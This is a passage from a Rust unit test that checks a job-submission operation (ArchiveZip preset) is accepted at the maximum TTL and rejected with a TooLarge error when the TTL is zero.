            input,
            worker: b.me(),
            ttl_ms: crate::compute::MAX_JOB_TTL_MS,
        };
        assert!(a.append_local(ok, 2_000).is_ok());
        let zero = OpKind::JobSubmit { preset: Preset::ArchiveZip, input, worker: b.me(), ttl_ms: 0 };
        assert_eq!(a.append_local(zero, 2_001), Err(LocalError::TooLarge));
    }
}
